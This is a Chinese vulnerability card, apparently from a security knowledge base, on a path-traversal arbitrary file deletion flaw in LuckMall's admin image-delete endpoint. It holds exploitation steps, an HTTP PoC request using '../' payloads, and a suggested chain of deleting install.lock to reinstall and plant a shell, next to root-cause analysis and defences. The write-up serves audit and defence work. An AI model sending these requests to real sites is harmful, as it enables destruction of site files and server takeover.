---
id: web-php-luckmall-admin-file-delete-filepaths-traversal-unlink
title: LuckMall 商城后台图片删除 filepaths 参数直拼 public/images 前缀，路径穿越任意文件删除
type: scenario
domain: web
path: web/php
technique: admin-image-delete-filepaths-concat-traversal-unlink
aliases:
- LuckMall 任意文件删除
- filepaths 数组删除
- admin file delete 目录穿越
- deleteFile 任意删除
- 后台删除 logo
tags:
- php
- thinkphp
- file-delete
- arbitrary-file-deletion
- path-traversal
- unlink
- backend
- source-audit
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V843
  verified_at: '2026-11-16T03:12:59+08:00'
  notes: 已对照原文与截图核对；filepaths[]循环拼public/images/前缀、../s.txt改包返回200与源码一致；原文未给版本号故未设versions
---

## 一句话结论

LuckMall 商城后台图片管理删除接口 `application/admin/controller/File.php::delete` 把请求参数 `filepaths[]` 的每个值原样拼到 `<root>/public/images/` 之后交给 `deleteFile()` 删除，既不做 `../` 过滤也不做 `realpath` 前缀校验；把值改成 `../s.txt` 即可穿越出 images 目录删除站点任意可写文件（原文实测删除商店 logo，改包 `../s.txt` 请求返回成功）。

## 原理

- 删除代码（原文截图）：
  - `foreach ($request->param('filepaths') as $key => $value) {`
  - `$filepath = str_replace('\\', '/', Env::get('root_path').Env::get('ds').'public/images/').$value;`
  - `deleteFile($filepath);`
- `str_replace('\\','/')` 只作用在前缀常量部分，用户传入的 `$value` 被原样拼接，`../` 完整保留；`deleteFile()` 内部对拼接后的路径直接执行删除，没有白名单、没有 `realpath` 归一化后的目录前缀比较。
- 所有 `filepaths[]` 删除完成后统一 `return jsonSuccess()`，异常才进入 catch 返回失败。因此 HTTP 200 / `{"code":200,...}` 只说明循环执行未抛异常，具体文件是否真实存在并被删除，需以目标文件消失为准；但源码路径完全可控，删除原语成立。
- 为什么危害成立：删除参数出现在后台图片管理功能里，正常用途只能删除 `public/images/` 内的图片；一旦缺少路径约束，删除能力就扩展到 Web 进程可写的整个文件系统范围，可删除 `install.lock`、配置文件、`.htaccess`、其它站点/共享目录文件，配合重装流程或文件包含形成二次利用。
- 同类接口在用户侧 wxapi 中也没有校验（原文仅提出，未打通），说明该系统的文件操作普遍缺少路径安全设计。

## 触发条件

- 攻击者已登录后台管理员账号（接口位于 admin 控制器）；
- `/admin/file/delete` 可达，参数形如 `filepaths[]=<任意相对路径>`；
- Web 进程对目标文件有删除权限；
- 目标文件位于 `<root>/public/images/` 之外时可用 `../` 逐级穿越，Windows/Linux 均适用（前缀中的分隔符已被统一为 `/`）。

## 利用步骤

1. 登录后台，进入「设置中心 → 图片管理」。
2. 正常删除图片时抓包，观察请求：`POST /admin/file/delete`，body 为 `filepaths[]=mail_logo_0[luck1600156807luck].png`（删除站点 logo）。
3. 修改 `filepaths[]` 为穿越路径，如 `filepaths[]=../s.txt` 删除 `public/s.txt`；继续加 `../` 可删除站点根目录及更上层文件。
4. 响应 `{"code":200,"data":{},"message":"操作成功"}`；对每个目标应验证文件是否确实消失（响应为统一成功，不区分文件是否存在）。
5. 组合利用：删除 `install.lock` 后若重装流程可用则可重装写 shell；删除 `.htaccess`、缓存或配置文件可配合其它漏洞。

## PoC

```http
POST /admin/file/delete HTTP/1.1
Host: target
Cookie: <管理员会话 Cookie>
Content-Type: application/x-www-form-urlencoded

filepaths%5B%5D=..%2Fs.txt
```

（`..%2Fs.txt` 即 `../s.txt`，相对 `public/images/` 穿越到 `public/s.txt`；可改为 `../../install.lock` 等目标。原文响应为 HTTP 200、`{"code":200,"data":{},"message":"操作成功"}`。）

## 变体与关联

- 同文章后台上传接口 `File::upload` 同样缺扩展名校验，可直接 getshell，见 `web-generic-file-upload-luckmall-admin-image-upload-no-extension-php`。
- 同类「后台参数直拼上传前缀 + unlink」案例：[[web-php-beescms-admin-ajax-del-pic-traversal-unlink]]、[[web-php-yxcms-admin-files-del-photo-delpic-arbitrary-file-delete]]、[[web-php-wuzhicms-attachment-del-url-arbitrary-file-delete]]；本卡差异是参数为 `filepaths[]` 数组逐个删除、前缀为 `public/images/`。

## 检测与防御

- 删除前对拼接路径执行 `realpath()` 归一化，并与上传目录的 `realpath()` 前缀做严格比较，拒绝 `../`、绝对路径、空字节等输入；不要只对前缀做字符替换。
- 删除接口只接受服务端生成的图片标识（如数据库 ID），由服务端反查路径，不接受客户端路径。
- Web 进程使用最小权限账户；`install.lock`、配置文件、`.htaccess` 等关键文件设为只读/不可删除，或移出应用目录。
- 审计删除操作的原始参数、归一化后的绝对路径与结果，对批量/穿越形式的删除告警。
